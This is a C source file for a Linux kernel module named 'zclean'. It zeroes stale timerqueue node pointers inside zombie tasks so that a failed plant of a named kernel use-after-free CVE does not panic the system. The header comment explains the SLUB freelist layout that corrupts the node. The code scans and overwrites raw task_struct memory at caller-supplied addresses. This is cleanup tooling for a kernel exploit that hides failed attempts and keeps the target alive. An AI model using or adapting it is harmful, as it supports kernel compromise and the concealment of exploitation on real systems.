// SPDX-License-Identifier: GPL-2.0-only
/*
 * zclean - clear stale timerqueue pointers in zombie tasks.
 *
 * A failed CVE-2026-98260 plant leaves the target task's
 * posix_cputimers.bases[CPUCLOCK_SCHED] queue pointing at a freed
 * k_itimer node.  SLUB stores the freelist pointer in the middle of a
 * normal cache object:
 *
 *     s->offset = ALIGN_DOWN(object_size / 2, sizeof(void *))
 *
 * For the 0x108-byte k_itimer cache that is 0x80, while the queued
 * timerqueue_node starts at 0x78, so node.rb_right (0x78 + 8) is
 * overwritten by the freelist pointer as soon as the object is freed.
 * Reaping such a task makes posix_cpu_timers_exit() -> rb_erase()
 * dereference that value and panic.
 *
 * release_task() only walks the queue through the cached first node
 * (timerqueue_head.rb_root.rb_leftmost).  Clearing every task_struct
 * word that equals the stale node address makes cleanup_timerqueue()
 * see an empty queue and return before it touches the node at all.
 *
 * The module deliberately does not hardcode posix_cputimers offsets:
 * the caller passes the zombie PID and the node address (k_itimer plus
 * the build's KITIMER_IT_CPU_NODE, 0x78 on PD2254).  The task_struct
 * allocation is scanned for matching words; normally this hits the
 * rb_root word and the cached leftmost word.
 *
 * The caller must only pass zombie PIDs (state Z in /proc/<pid>/stat)
 * whose holder is not reaping them concurrently.
 *
 * Usage:
 *   insmod zclean.ko pids=123,456 nodes=0xffff...,0xffff...
 *   insmod zclean.ko pids=123 nodes=0xffff... scan_len=5248
 */
#include <asm/barrier.h>
#include <linux/errno.h>
#include <linux/init.h>
#include <linux/kernel.h>
#include <linux/module.h>
#include <linux/pid.h>
#include <linux/sched.h>

#define ZC_MAX_PAIRS 64
#define ZC_DEFAULT_SCAN_LEN 0x1480UL
#define ZC_MAX_SCAN_LEN 0x2000UL

static int pids[ZC_MAX_PAIRS];
static int npids;
module_param_array(pids, int, &npids, 0);
MODULE_PARM_DESC(pids, "zombie task PIDs");

static unsigned long nodes[ZC_MAX_PAIRS];
static int nnodes;
module_param_array(nodes, ulong, &nnodes, 0);
MODULE_PARM_DESC(nodes, "stale timerqueue_node addresses (k_itimer + 0x78)");

static unsigned long scan_off;
module_param(scan_off, ulong, 0);
MODULE_PARM_DESC(scan_off, "task_struct scan start offset (default 0)");

static unsigned long scan_len = ZC_DEFAULT_SCAN_LEN;
module_param(scan_len, ulong, 0);
MODULE_PARM_DESC(scan_len, "bytes to scan from scan_off (default 0x1480)");

static int __init zclean_init(void)
{
	int i, cleaned = 0, skipped = 0;

	if (npids != nnodes) {
		pr_err("zclean: pids/nodes count mismatch (%d/%d)\n",
		       npids, nnodes);
		return -EINVAL;
	}
	if (scan_off > ZC_MAX_SCAN_LEN)
		scan_off = 0;
	if (!scan_len)
		scan_len = ZC_DEFAULT_SCAN_LEN;
	if (scan_len > ZC_MAX_SCAN_LEN - scan_off)
		scan_len = ZC_MAX_SCAN_LEN - scan_off;
	scan_off &= ~(unsigned long)(sizeof(unsigned long) - 1);
	scan_len &= ~(unsigned long)(sizeof(unsigned long) - 1);

	for (i = 0; i < npids; i++) {
		struct task_struct *t;
		struct pid *pid;
		unsigned long *p, *end;
		int hits = 0;

		pid = find_get_pid(pids[i]);
		if (!pid) {
			pr_warn("zclean: pid=%d not found\n", pids[i]);
			skipped++;
			continue;
		}
		t = pid_task(pid, PIDTYPE_PID);
		if (!t) {
			pr_warn("zclean: pid=%d has no task\n", pids[i]);
			put_pid(pid);
			skipped++;
			continue;
		}

		p = (unsigned long *)((char *)t + scan_off);
		end = (unsigned long *)((char *)t + scan_off + scan_len);
		for (; p < end; p++) {
			if (READ_ONCE(*p) != nodes[i])
				continue;
			WRITE_ONCE(*p, 0UL);
			pr_info("zclean: pid=%d node=%#lx zeroed at task+%#lx\n",
				pids[i], nodes[i],
				(unsigned long)((char *)p - (char *)t));
			hits++;
		}

		if (!hits)
			pr_warn("zclean: pid=%d node=%#lx not found\n",
				pids[i], nodes[i]);
		else
			cleaned++;
		put_pid(pid);
	}

	/*
	 * The caller reaps the sanitized tasks after insmod returns; make the
	 * zero stores visible before that can happen on another CPU.
	 */
	smp_mb();
	pr_info("zclean: done cleaned=%d skipped=%d total=%d\n",
		cleaned, skipped, npids);
	return 0;
}

static void __exit zclean_exit(void)
{
}

module_init(zclean_init);
module_exit(zclean_exit);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("clear stale posix CPU timerqueue node pointers in zombies");
